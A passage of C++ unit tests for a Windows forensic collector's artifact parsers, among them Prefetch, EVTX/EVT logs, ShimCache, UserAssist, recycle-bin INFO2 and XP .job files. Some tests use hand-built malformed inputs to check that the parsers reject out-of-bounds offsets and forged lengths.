		0x59, 0x00, 0x53, 0x00, 0x00, 0x00, 0x00, 0x13, 0x28, 0x00, 0x00, 0x00, 0x17, 0x00, 0x00, 0x00,
		0x00, 0xD4, 0xA6, 0x7A, 0x39, 0x5B, 0xDD, 0x01, 0xB2, 0xF5, 0x7A, 0xE4, 0x58, 0x00, 0x00, 0x00,
		0x30, 0x00, 0x00, 0x00, 0x88, 0x00, 0x00, 0x00, 0x03, 0x00, 0x00, 0x00, 0x77, 0x7A, 0x63, 0x73,
		0x5C, 0x00, 0x44, 0x00, 0x45, 0x00, 0x56, 0x00, 0x49, 0x00, 0x43, 0x00, 0x45, 0x00, 0x5C, 0x00,
		0x48, 0x00, 0x41, 0x00, 0x52, 0x00, 0x44, 0x00, 0x44, 0x00, 0x49, 0x00, 0x53, 0x00, 0x4B, 0x00,
		0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x55, 0x00, 0x4D, 0x00, 0x45, 0x00, 0x31, 0x00, 0x00, 0x00,
		0x01, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00, 0x28, 0x0A, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00,
		0x3B, 0x0A, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x05, 0x00,
		0x1C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x1D, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00,
		0x18, 0x00, 0x5C, 0x00, 0x44, 0x00, 0x45, 0x00, 0x56, 0x00, 0x49, 0x00, 0x43, 0x00, 0x45, 0x00,
		0x5C, 0x00, 0x48, 0x00, 0x41, 0x00, 0x52, 0x00, 0x44, 0x00, 0x44, 0x00, 0x49, 0x00, 0x53, 0x00,
		0x4B, 0x00, 0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x55, 0x00, 0x4D, 0x00, 0x45, 0x00, 0x31, 0x00,
		0x5C, 0x00, 0x00, 0x00, 0x20, 0x00, 0x5C, 0x00, 0x44, 0x00, 0x45, 0x00, 0x56, 0x00, 0x49, 0x00,
		0x43, 0x00, 0x45, 0x00, 0x5C, 0x00, 0x48, 0x00, 0x41, 0x00, 0x52, 0x00, 0x44, 0x00, 0x44, 0x00,
		0x49, 0x00, 0x53, 0x00, 0x4B, 0x00, 0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00, 0x55, 0x00, 0x4D, 0x00,
		0x45, 0x00, 0x31, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00,
		0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x00, 0x00, 0x29, 0x00, 0x5C, 0x00, 0x44, 0x00, 0x45, 0x00,
		0x56, 0x00, 0x49, 0x00, 0x43, 0x00, 0x45, 0x00, 0x5C, 0x00, 0x48, 0x00, 0x41, 0x00, 0x52, 0x00,
		0x44, 0x00, 0x44, 0x00, 0x49, 0x00, 0x53, 0x00, 0x4B, 0x00, 0x56, 0x00, 0x4F, 0x00, 0x4C, 0x00,
		0x55, 0x00, 0x4D, 0x00, 0x45, 0x00, 0x31, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x49, 0x00, 0x4E, 0x00,
		0x44, 0x00, 0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x53, 0x00, 0x59, 0x00, 0x53, 0x00,
		0x54, 0x00, 0x45, 0x00, 0x4D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x03, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00
	};
	Prefetch p(L"SPOOLSV.EXE-282F76A7.pf");
	const ULONGLONG lastRun = p.parse(file.data(), file.size()) == ERROR_SUCCESS && p.last_runsUtc.size() == 1
		? ((ULONGLONG)p.last_runsUtc[0].dwHighDateTime << 32) | p.last_runsUtc[0].dwLowDateTime : 0;
	check(!p.unsupportedFormat && p.version == 17 && p.run_count == 1 && lastRun == 134363796949218750ULL
	      && p.hash_string == L"282F76A7" && p.volumes.size() == 1 && p.volumes[0].serialNumber == L"E47AF5B2"
	      && p.filenames.size() == 2 && p.filenames[0].filename == L"\\DEVICE\\HARDDISKVOLUME1\\WINDOWS\\SYSTEM32\\GDI32.DLL"
	      && !p.filenames[0].referenceKnown,
	      "Prefetch 17: run count, last run, volume and files as libscca reads them, no $MFT reference");
}

/*! The MD5 of a file that cannot be read: none, where 32 zeros were given —
 *  logged as the raw hive's identity before its replay. */
void md5OfUnreadableFile() {
	const std::filesystem::path missing = std::filesystem::temp_directory_path() / L"wac-no-such-file.bin";
	check(QuickDigest5::fileToHash(missing).empty() && QuickDigest5::digestFile(missing).empty(),
	      "md5: a file not opened has no digest, not 32 zeros");
	const std::filesystem::path file = std::filesystem::temp_directory_path() / L"wac-md5.bin";
	std::ofstream(file, std::ios::binary) << "abc";
	check(QuickDigest5::fileToHash(file) == L"900150983CD24FB0D6963F7D28E17F72", "md5: a file read whole, RFC 1321's abc");
	std::error_code ec;
	std::filesystem::remove(file, ec);
}

/*! OperatingSystem.json without the clock's snapshot: no uptime 0 with its
 *  source, which would claim a measurement never made. */
void systemWithoutClock() {
	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-system-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	const std::wstring outputDir = conf._outputDir, jsonFolder = conf.jsonFolder;
	conf._outputDir = root.wstring();
	conf.jsonFolder.clear();
	SystemInfo system;
	std::string json;
	check(system.toJson() == ERROR_SUCCESS && readWholeFile(root / L"OperatingSystem.json", 1 << 20, json)
	      && json.find("UptimeSeconds") == std::string::npos && json.find("BootTimeSource") == std::string::npos,
	      "system: no clock snapshot, no uptime nor boot-time source");
	conf._outputDir = outputDir;
	conf.jsonFolder = jsonFolder;
	std::filesystem::remove_all(root, ec);
}

/*! LSA's strings: a length and a buffer. Read up to a NUL, a buffer without
 *  one went past its Length; a null buffer crashed the collection. */
void lsaStrings() {
	wchar_t text[] = { L'w', L'a', L'c', L'X', L'Y' };   // no terminating NUL
	LSA_UNICODE_STRING s{ 3 * sizeof(WCHAR), sizeof text, text };
	check(lsaText(s) == L"wac", "sessions: an LSA string read up to its Length, not to a NUL");
	LSA_UNICODE_STRING empty{ 0, 0, nullptr };
	check(lsaText(empty).empty(), "sessions: a null buffer gives an empty text");
}

/*! A JSON file written on a full medium: Wine maps Linux's /dev/full to
 *  Z:\\dev\\full, where every write fails for want of room. The file used to
 *  be reported written, truncated. Run where Z:\\dev is Linux's /dev (Wine's
 *  root on Z:) — the device itself is no file to Wine's exists(). */
void jsonOnFullMedium() {
	std::error_code ec;
	if (!std::filesystem::is_directory(L"Z:\\dev", ec)) return;
	const std::wstring jsonFolder = conf.jsonFolder;
	conf.jsonFolder = L"Z:\\dev";
	Json big = Json::arr();
	for (int i = 0; i < 20000; ++i) big.push(Json::str(L"a value that fills the stream's buffer"));
	check(writeJsonFile("full", big) == E_FAIL, "json: a file the medium could not hold reported, not written");
	conf.jsonFolder = jsonFolder;
}

/*! The light XML reader: a CDATA section's text kept as written, a
 *  character reference past U+FFFF as its surrogate pair — it was cut to 16
 *  bits, and the CDATA's "&lt;" decoded into a '<'. */
void xmlCdataAndAstralReference() {
	const std::unique_ptr<XmlNode> root = xmlParse(L"<a><![CDATA[&lt;x]]> &amp; &#x1F600;</a>", true);
	check(root && root->text == L"&lt;x & \xD83D\xDE00", "xml: CDATA kept as written, entities decoded outside it");
	check(xmlDecodeEntities(L"&#128512;") == L"\xD83D\xDE00", "xml: a decimal reference past U+FFFF as a surrogate pair");
}

/*! An index.dat built here: an old URL record declaring four blocks, a LEAK
 *  written inside it, at its second block. The walk of the blocks stepped
 *  over the URL's declared size and never saw the LEAK. */
void ieIndexRecordInsideAnOlder() {
	std::vector<uint8_t> d(0x4000 + 4 * 128, 0);
	std::memcpy(d.data(), "Client UrlCache MMF Ver 5.2", 28);
	std::memcpy(d.data() + 0x4000, "URL ", 4);
	writeLittleEndian<uint32_t>(d.data() + 0x4004, 4);
	std::memcpy(d.data() + 0x4080, "LEAK", 4);
	writeLittleEndian<uint32_t>(d.data() + 0x4084, 1);
	IeIndexFile file;
	bool leak = false;
	check(parseIeIndexDat(d.data(), d.size(), file), "index.dat: built file read");
	for (const IeIndexRecord& r : file.records) leak = leak || (r.kind == L"LEAK" && r.offset == 0x4080);
	check(leak, "index.dat: a record written inside an older one's declared blocks walked, not stepped over");
}

/*! A WEVT_TEMPLATE forged with offsets near 2^32: summed in 32 bits, the
 *  provider's offset + 20 and the block's + 16 wrapped to a few bytes, passed
 *  the bound and sent memcmp 4 GiB past the resource. Both are refused. */
void wevtOffsetsNear4GiB() {
	std::vector<uint8_t> d(64, 0);
	std::memcpy(d.data(), "CRIM", 4);
	writeLittleEndian<uint32_t>(d.data() + 12, 1);             // one provider
	writeLittleEndian<uint32_t>(d.data() + 32, 0xFFFFFFF0u);   // its offset
	WevtMetadata meta;
	check(meta.analyse(d, L"") == 0, "wevt: a provider offset near 2^32 refused, nothing read past the resource");
	writeLittleEndian<uint32_t>(d.data() + 32, 36);
	std::memcpy(d.data() + 36, "WEVT", 4);
	writeLittleEndian<uint32_t>(d.data() + 48, 1);             // one descriptor
	writeLittleEndian<uint32_t>(d.data() + 56, 0xFFFFFFF8u);   // its block
	check(meta.analyse(d, L"") == 0, "wevt: a descriptor block near 2^32 refused, nothing read past the resource");
}

/*! A .customDestinations-ms built here: the header (version 2, three
 *  categories), then a custom category "Pinned" of one entry, a known one
 *  (recent), the tasks; each closed by its footer. The word at 0 is the
 *  version: read as a kind, every file was "User tasks". */
void customDestinationCategoriesRead() {
	std::vector<uint8_t> f;
	auto u32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) f.push_back((uint8_t)(v >> (8 * i))); };
	auto footer = [&]() { u32(0xBABFFBABu); };
	u32(2); u32(3); u32(0);
	u32(0); f.push_back(6); f.push_back(0);
	for (char ch : std::string("Pinned")) { f.push_back((uint8_t)ch); f.push_back(0); }
	u32(1);
	for (int i = 0; i < 40; ++i) f.push_back(0x4C);            // its shortcut, not parsed here
	footer();
	u32(1); u32(2); footer();
	u32(2); u32(0); footer();
	const std::vector<CustomCategoryHeader> c = customDestinationCategories(f.data(), f.size());
	check(c.size() == 3 && c[0].kind == 0 && c[0].name == L"Pinned" && c[0].entries == 1
	      && c[1].kind == 1 && c[1].knownId == 2 && c[2].kind == 2 && c[2].entries == 0,
	      "custom jump list: the categories walked from the header — custom and its name, known (recent), tasks");
	check(c.size() == 3 && c[1].toJson().find(L"KnownCategory") && c[1].toJson().find(L"KnownCategory")->text() == L"Recent"
	      && !c[1].toJson().find(L"Entries"), "custom jump list: a known category named, no entry count");
	f[0] = 3;
	check(customDestinationCategories(f.data(), f.size()).empty(), "custom jump list: another version not read as categories");
	check(customDestinationCategories(f.data(), 10).empty(), "custom jump list: a header cut short gives none");
}

/*! An .evtx forged here: one record, a template instance whose element `<E>`
 *  holds one substitution, a double (BinXML type 0x0C). Windows' XML gives
 *  it 15 significant digits: 13437911542.342863 is "13437911542.3429" there
 *  (AppReadiness, Server 2022 Core); the shortest text kept 17. */
void evtxDoubleAsWindows() {
	const std::filesystem::path file = std::filesystem::temp_directory_path() / L"wac-double.evtx";
	std::vector<uint8_t> f(4096 + 65536, 0);
	std::memcpy(f.data(), "ElfFile", 8);
	writeLittleEndian<uint16_t>(f.data() + 42, 1);
	uint8_t* c = f.data() + 4096;
	std::memcpy(c, "ElfChnk", 8);
	writeLittleEndian<uint32_t>(c + 48, 629);                  // the live records end
	writeLittleEndian<uint32_t>(c + 512, 0x2a2a);              // the record: signature, size, id
	writeLittleEndian<uint32_t>(c + 516, 117);
	writeLittleEndian<uint64_t>(c + 520, 1);
	const uint8_t document[] = {
		0x0F, 0x01, 0x01, 0x00,                                // fragment header
		0x0C, 0x01, 0, 0, 0, 0, 38, 0x02, 0, 0,                // template instance, its definition in place (550)
		0, 0, 0, 0,  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,   // definition: next, GUID
		34, 0, 0, 0,                                           // its fragment's size
		0x0F, 0x01, 0x01, 0x00,                                // the fragment: header
		0x01, 0xFF, 0xFF, 22, 0, 0, 0, 0x4D, 0x02, 0, 0,       // <E: dependency, size, name at 589 (in place)
		0, 0, 0, 0, 0, 0, 1, 0, 'E', 0, 0, 0,                  // the name: 1 character, "E", terminator
		0x02,                                                  // >
		0x0D, 0, 0, 0x0C,                                      // substitution 0, a double
		0x04, 0x00,                                            // </E>, end of the fragment
		1, 0, 0, 0, 8, 0, 0x0C, 0,                             // the values: one, 8 bytes, a double
		0, 0, 0, 0, 0, 0, 0, 0,                                // its bytes, written below
		0x00 };                                                // end of the document
	std::memcpy(c + 536, document, sizeof document);
	const double elapsed = 13437911542.342863;
	std::memcpy(c + 616, &elapsed, 8);
	writeLittleEndian<uint32_t>(c + 625, 117);                 // the size, again at the end
	std::ofstream(file, std::ios::binary).write(reinterpret_cast<const char*>(f.data()), (std::streamsize)f.size());
	std::vector<std::wstring> xml;
	check(EvtxReadFile(file.wstring(), [&](const EvtxRecord& e) { xml.push_back(e.xml); return true; }) == ERROR_SUCCESS
	      && xml.size() == 1 && xml[0] == L"<E>13437911542.3429</E>",
	      "evtx: a double written with Windows' 15 significant digits");
	std::error_code ec;
	std::filesystem::remove(file, ec);
}

/*! An .evtx forged here: one record, an element `<E>` whose content is a CDATA
 *  section "ab". Its token is the type, a length in characters, the UTF-16
 *  text; read with a name's layout (length at 6, text at 8), the text came
 *  from the wrong place. */
void evtxCdata() {
	const std::filesystem::path file = std::filesystem::temp_directory_path() / L"wac-cdata.evtx";
	std::vector<uint8_t> f(4096 + 65536, 0);
	std::memcpy(f.data(), "ElfFile", 8);
	writeLittleEndian<uint16_t>(f.data() + 42, 1);
	uint8_t* c = f.data() + 4096;
	std::memcpy(c, "ElfChnk", 8);
	writeLittleEndian<uint32_t>(c + 48, 577);                  // the live records end
	writeLittleEndian<uint32_t>(c + 512, 0x2a2a);              // the record: signature, size, id
	writeLittleEndian<uint32_t>(c + 516, 65);
	writeLittleEndian<uint64_t>(c + 520, 1);
	const uint8_t document[] = {
		0x0F, 0x01, 0x01, 0x00,                                // fragment header
		0x01, 0xFF, 0xFF, 25, 0, 0, 0, 0x27, 0x02, 0, 0,       // <E: dependency, size, name at 551 (in place)
		0, 0, 0, 0, 0, 0, 1, 0, 'E', 0, 0, 0,                  // the name: 1 character, "E", terminator
		0x02,                                                  // >
		0x07, 2, 0, 'a', 0, 'b', 0,                            // CDATA: 2 characters, "ab"
		0x04, 0x00 };                                          // </E>, end of the document
	std::memcpy(c + 536, document, sizeof document);
	writeLittleEndian<uint32_t>(c + 573, 65);                  // the size, again at the end
	std::ofstream(file, std::ios::binary).write(reinterpret_cast<const char*>(f.data()), (std::streamsize)f.size());
	std::vector<std::wstring> xml;
	check(EvtxReadFile(file.wstring(), [&](const EvtxRecord& e) { xml.push_back(e.xml); return true; }) == ERROR_SUCCESS
	      && xml.size() == 1 && xml[0] == L"<E>ab</E>",
	      "evtx: a CDATA section's text read after its length, not with a name's layout");
	std::error_code ec;
	std::filesystem::remove(file, ec);
}

/*! A classic .evt log built here: a header of 0x30 bytes and a circular
 *  area of 0x100, its oldest record at 0xF0 reaching the end and going on
 *  after the header, a second record, then the end-of-file record. Both are
 *  read, in order, as the XML of a classic source; a forged length ends the
 *  walk without a read past the file. */
void classicEventLog() {
	auto record = [](uint32_t number, uint32_t eventId, const std::wstring& text) {
		std::vector<uint8_t> r(0x38, 0);
		auto put = [&](const std::wstring& w) { for (wchar_t c : w) { r.push_back((uint8_t)c); r.push_back(0); } r.push_back(0); r.push_back(0); };
		put(L"Src");
		put(L"PC");
		const size_t strings = r.size();
		put(text);
		r.resize((r.size() + 3) / 4 * 4 + 4);   // aligned on 4 bytes, as Windows writes them, then the trailing length
		const uint32_t length = (uint32_t)r.size();
		writeLittleEndian<uint32_t>(r.data(), length);
		memcpy(r.data() + 4, "LfLe", 4);
		writeLittleEndian<uint32_t>(r.data() + 8, number);
		writeLittleEndian<uint32_t>(r.data() + 12, 1700000000);   // 2023-11-14T22:13:20Z
		writeLittleEndian<uint32_t>(r.data() + 16, 1700000000);
		writeLittleEndian<uint32_t>(r.data() + 20, eventId);
		writeLittleEndian<uint16_t>(r.data() + 24, 1);            // error
		writeLittleEndian<uint16_t>(r.data() + 26, 1);
		writeLittleEndian<uint32_t>(r.data() + 36, (uint32_t)strings);
		writeLittleEndian<uint32_t>(r.data() + 44, (uint32_t)strings);
		writeLittleEndian<uint32_t>(r.data() + 52, (uint32_t)strings);
		writeLittleEndian<uint32_t>(r.data() + length - 4, length);
		return r;
	};
	std::vector<uint8_t> log(0x130, 0);
	writeLittleEndian<uint32_t>(log.data(), 0x30);
	memcpy(log.data() + 4, "LfLe", 4);
	writeLittleEndian<uint32_t>(log.data() + 0x10, 0xF0);   // the oldest record
	auto place = [&](size_t at, const std::vector<uint8_t>& r) {
		for (size_t i = 0; i < r.size(); ++i) log[0x30 + (at - 0x30 + i) % 0x100] = r[i];
	};
	const std::vector<uint8_t> first = record(1, 0xC0000005, L"first"), second = record(2, 7, L"second");
	place(0xF0, first);                                     // 0x40 bytes before the end, the rest after the header
	const size_t next = 0x30 + (0xF0 - 0x30 + first.size()) % 0x100;
	place(next, second);
	const size_t eof = next + second.size();
	writeLittleEndian<uint32_t>(log.data() + eof, 0x28);
	writeLittleEndian<uint32_t>(log.data() + eof + 4, 0x11111111);
	const std::wstring file = (std::filesystem::temp_directory_path() / L"wac-classic-test.evt").wstring();
	{ std::ofstream(std::filesystem::path(file), std::ios::binary).write((const char*)log.data(), (std::streamsize)log.size()); }
	std::vector<std::wstring> xml;
	const HRESULT hr = EvtReadFile(file, L"System", [&](const EvtxRecord& e) { xml.push_back(e.xml); return true; });
	check(hr == ERROR_SUCCESS && xml.size() == 2 && xml[0].find(L"<EventID Qualifiers='49152'>5</EventID>") != std::wstring::npos
	      && xml[0].find(L"<Data>first</Data>") != std::wstring::npos && xml[0].find(L"<Level>2</Level>") != std::wstring::npos
	      && xml[0].find(L"SystemTime='2023-11-14T22:13:20") != std::wstring::npos && xml[1].find(L"<Data>second</Data>") != std::wstring::npos
	      && xml[1].find(L"<Channel>System</Channel>") != std::wstring::npos,
	      "evt: a record across the end of the area read whole, then the next, as the XML of a classic source");
	writeLittleEndian<uint32_t>(log.data() + next, 0x7FFFFFF0);   // the second record's length forged
	{ std::ofstream(std::filesystem::path(file), std::ios::binary).write((const char*)log.data(), (std::streamsize)log.size()); }
	xml.clear();
	check(EvtReadFile(file, L"System", [&](const EvtxRecord& e) { xml.push_back(e.xml); return true; }) == S_FALSE && xml.size() == 1,
	      "evt: a forged length read past the file, or the records before it lost");
	std::filesystem::remove(std::filesystem::path(file));
}

/*! UserAssist of Windows XP: the value Explorer wrote on the XP VM for
 *  Notepad, started twice from the Run box — a counter of 7 from its base of
 *  5, the last run after it; no focus fields given. */
void userAssistXp() {
	const std::vector<BYTE> value = { 0x01, 0x00, 0x00, 0x00, 0x07, 0x00, 0x00, 0x00, 0x10, 0x84, 0xD2, 0x17, 0x1D, 0x5D, 0xDD, 0x01 };
	UserAssist u(L"{75048700-EF1F-11D0-9888-006097DEACF9}", L"HRZR_EHACNGU:P:\\JVAQBJF\\Flfgrz32\\abgrcnq.rkr", value, L"S-1-5-18");
	const Json o = u.toJson();
	const Json* count = o.find(L"Count");
	check(u.Name == L"UEME_RUNPATH:C:\\WINDOWS\\System32\\notepad.exe" && count && count->text() == L"2"
	      && !o.find(L"FocusCount") && !o.find(L"FocusTimeMs")
	      && u.lastRunUtc.dwLowDateTime == 0x17D28410 && u.lastRunUtc.dwHighDateTime == 0x01DD5D1D,
	      "UserAssist XP: 2 runs from a counter of 7, the last run, no focus fields");
}

/*! ShimCache of Windows XP (0xDEADBEEF): a value built around the first
 *  entry of the XP VM's cache (services.exe, as Windows wrote it), stored
 *  second, and a made-up entry stored first; the LRU table puts them the
 *  other way round, which the cache positions must follow. */
void shimcacheWindowsXp() {
	const std::vector<BYTE> servicesPath = { 0x5C, 0x00, 0x3F, 0x00, 0x3F, 0x00, 0x5C, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x57, 0x00, 0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x73, 0x00, 0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00, 0x73, 0x00, 0x65, 0x00, 0x72, 0x00, 0x76, 0x00, 0x69, 0x00, 0x63, 0x00, 0x65, 0x00, 0x73, 0x00, 0x2E, 0x00, 0x65, 0x00, 0x78, 0x00, 0x65, 0x00 };
	const std::vector<BYTE> servicesTail = { 0x00, 0x20, 0x7C, 0x22, 0xCB, 0x2B, 0xC1, 0x01, 0x00, 0x8C, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x78, 0xB3, 0x45, 0xDC, 0x20, 0x5D, 0xDD, 0x01 };   // modified, size, updated
	std::vector<BYTE> value(0x190 + 2 * 552, 0);
	writeLittleEndian<uint32_t>(value.data(), 0xDEADBEEF);
	writeLittleEndian<uint32_t>(value.data() + 4, 96);
	writeLittleEndian<uint32_t>(value.data() + 8, 2);
	writeLittleEndian<uint32_t>(value.data() + 0x10, 1);   // position 0: the entry stored second
	writeLittleEndian<uint32_t>(value.data() + 0x14, 0);
	const std::wstring other = L"\\??\\C:\\other.exe";
	for (size_t i = 0; i < other.size(); ++i) writeLittleEndian<uint16_t>(value.data() + 0x190 + 2 * i, (uint16_t)other[i]);
	std::copy(servicesPath.begin(), servicesPath.end(), value.begin() + 0x190 + 552);
	std::copy(servicesTail.begin(), servicesTail.end(), value.begin() + 0x190 + 552 + 528);
	Shimcaches s;
	check(s.parse(value) == S_OK && !s.unsupportedFormat && s.shimcaches.size() == 2
	      && s.shimcaches[0].path == L"\\??\\C:\\WINDOWS\\system32\\services.exe" && s.shimcaches[0].position == 0
	      && s.shimcaches[0].fileSizeKnown && s.shimcaches[0].fileSize == 101376
	      && s.shimcaches[0].lastModificationUtc.compare(0, 10, L"2001-08-23") == 0
	      && s.shimcaches[1].path == L"\\??\\C:\\other.exe" && s.shimcaches[1].position == 1,
	      "ShimCache of Windows XP: entries in the LRU table's order, path, size, last modification");
	std::vector<BYTE> forged = value;
	writeLittleEndian<uint32_t>(forged.data() + 8, 0x7FFFFFFF);   // a count beyond the value
	Shimcaches f;
	check(f.parse(forged) == S_OK && f.shimcaches.size() == 2, "ShimCache of Windows XP: a forged count read past the value");
}

/*! Windows XP's setupapi.log: lines of the XP VM's log, a class install
 *  and a device install, each its section with its start, its operation,
 *  the device's instance and the outcome `#I121` states. */
void setupApiXp() {
	const std::wstring log =
		L"[SetupAPI Log]\r\nOS Version = 5.1.2600 Service Pack 1\r\n"
		L"[2026/10/13 17:38:19 280.16]\r\n"
		L"#-199 Executing \"C:\\WINDOWS\\system32\\setup.exe\" with command line: setup -newsetup\r\n"
		L"#I140 Installing device class: \"1394\" {6BDD1FC1-810F-11D0-BEC7-08002BE2092F}.\r\n"
		L"[2026/10/13 17:39:02 280.41]\r\n"
		L"#-198 Command line processed: C:\\WINDOWS\\system32\\services.exe\r\n"
		L"#I121 Device install of \"ROOT\\LEGACY_BEEP\\0000\" finished successfully.\r\n";
	const std::vector<SetupApiSection> s = parseSetupApiLog(log, L"C:\\WINDOWS\\setupapi.log");
	FILETIME first = {};
	parseSetupApiDate(L"2026/10/13 17:38:19", first);
	check(s.size() == 2 && s[0].line == 3 && CompareFileTime(&s[0].startLocal, &first) == 0
	      && s[0].operation.compare(0, 9, L"Executing") == 0 && s[0].subject.empty() && s[0].exitStatus.empty()
	      && s[1].subject == L"ROOT\\LEGACY_BEEP\\0000" && s[1].exitStatus == L"SUCCESS",
	      "setupapi XP: sections by their date line, operation, device instance and outcome");
}

/*! INFO2 of Windows XP: the header and the record of the XP VM's bin
 *  (C:\\wac-recycle.txt, sent to the bin from Explorer), rebuilt with the
 *  values measured; then a record cut short, which is not read. */
void recycleBinInfo2() {
	std::vector<uint8_t> info2(20 + 800, 0);
	const uint32_t header[] = { 5, 1, 1, 800, 6 };
	for (size_t i = 0; i < 5; ++i) writeLittleEndian<uint32_t>(info2.data() + 4 * i, header[i]);
	uint8_t* r = info2.data() + 20;
	const std::string ansi = "C:\\wac-recycle.txt";
	std::copy(ansi.begin(), ansi.end(), r);
	writeLittleEndian<uint32_t>(r + 260, 1);                       // Dc1
	writeLittleEndian<uint32_t>(r + 264, 2);                       // C:
	writeLittleEndian<uint64_t>(r + 268, 134365983773430000ULL);   // 2026-10-16T04:26:17.343Z
	writeLittleEndian<uint32_t>(r + 276, 4096);
	for (size_t i = 0; i < ansi.size(); ++i) writeLittleEndian<uint16_t>(r + 280 + 2 * i, (uint16_t)ansi[i]);
	std::vector<RecycledFile> files;
	check(parseInfo2(info2, L"C:\\RECYCLER\\S-1-5-21-1-2-3-500\\INFO2", L"S-1-5-21-1-2-3-500", files) && files.size() == 1
	      && files[0].originalPath == L"C:\\wac-recycle.txt" && files[0].recycledName == L"Dc1.txt" && files[0].size == 4096
	      && timeToIso8601Utc(files[0].deletedUtc).compare(0, 23, L"2026-10-16T04:26:17.343") == 0,
	      "INFO2: the XP record read — path, Dc copy, size, deletion");
	writeLittleEndian<uint32_t>(r + 264, 3);                       // D:
	files.clear();
	check(parseInfo2(info2, L"D:\\RECYCLER\\S-1-5-21-1-2-3-500\\INFO2", L"S-1-5-21-1-2-3-500", files) && files.size() == 1
	      && files[0].recycledName == L"Dd1.txt",
	      "INFO2: a file deleted from D: kept as Dd<n>, the drive's letter, not Dc");
	writeLittleEndian<uint32_t>(r + 264, 2);
	std::vector<uint8_t> cut(info2.begin(), info2.end() - 1);
	files.clear();
	check(parseInfo2(cut, L"x", L"s", files) && files.empty(), "INFO2: a record cut short read past the file");
}

/*! A .job of Windows XP: the task the XP VM's schtasks created (notepad.exe,
 *  once on 2026-10-16 at 23:59, never run), read as a task; cut short, it
 *  is refused. */
void jobFile() {
	const std::vector<uint8_t> job = {
		0x01, 0x05, 0x01, 0x00, 0xC8, 0x36, 0xEF, 0x58, 0x45, 0x45, 0x4E, 0x4D, 0x9F, 0x98, 0x4B, 0xEE,
		0xCF, 0x9A, 0xD3, 0x93, 0x46, 0x00, 0xD0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x3C, 0x00, 0x0A, 0x00,
		0x20, 0x00, 0x00, 0x00, 0x00, 0x14, 0x73, 0x0F, 0x00, 0x00, 0x00, 0x00, 0x03, 0x13, 0x04, 0x00,
		0x02, 0x00, 0x80, 0x21, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x20, 0x00, 0x43, 0x00, 0x3A, 0x00, 0x5C, 0x00, 0x57, 0x00,
		0x49, 0x00, 0x4E, 0x00, 0x44, 0x00, 0x4F, 0x00, 0x57, 0x00, 0x53, 0x00, 0x5C, 0x00, 0x73, 0x00,
		0x79, 0x00, 0x73, 0x00, 0x74, 0x00, 0x65, 0x00, 0x6D, 0x00, 0x33, 0x00, 0x32, 0x00, 0x5C, 0x00,
		0x6E, 0x00, 0x6F, 0x00, 0x74, 0x00, 0x65, 0x00, 0x70, 0x00, 0x61, 0x00, 0x64, 0x00, 0x2E, 0x00,
		0x65, 0x00, 0x78, 0x00, 0x65, 0x00, 0x00, 0x00, 0x00, 0x00, 0x0C, 0x00, 0x6E, 0x00, 0x6F, 0x00,
		0x74, 0x00, 0x65, 0x00, 0x70, 0x00, 0x61, 0x00, 0x64, 0x00, 0x2E, 0x00, 0x65, 0x00, 0x78, 0x00,
		0x65, 0x00, 0x00, 0x00, 0x0E, 0x00, 0x41, 0x00, 0x64, 0x00, 0x6D, 0x00, 0x69, 0x00, 0x6E, 0x00,
		0x69, 0x00, 0x73, 0x00, 0x74, 0x00, 0x72, 0x00, 0x61, 0x00, 0x74, 0x00, 0x6F, 0x00, 0x72, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x08, 0x00, 0x03, 0x13, 0x04, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x01, 0x00, 0x30, 0x00, 0x00, 0x00, 0xEA, 0x07, 0x0A, 0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x17, 0x00, 0x3B, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x00, 0x00
	};
	ScheduledTask t;
	check(parseJobFile(job, t) && t.actions.size() == 1 && t.actions[0].command == L"C:\\WINDOWS\\system32\\notepad.exe"
	      && t.author == L"Administrator" && t.jobStatus == L"HasNotRun" && t.enabled && t.triggers.size() == 1
	      && t.triggers[0].type == L"TimeTrigger" && t.triggers[0].start == L"2026-10-16T23:59:00"
	      && !t.lastRunTimeUtc.dwHighDateTime,
	      ".job: program, author, status, trigger of the XP task, no last run");
	ScheduledTask cut;
	check(!parseJobFile(std::vector<uint8_t>(job.begin(), job.begin() + 0x60), cut), ".job: a file cut in its strings read");
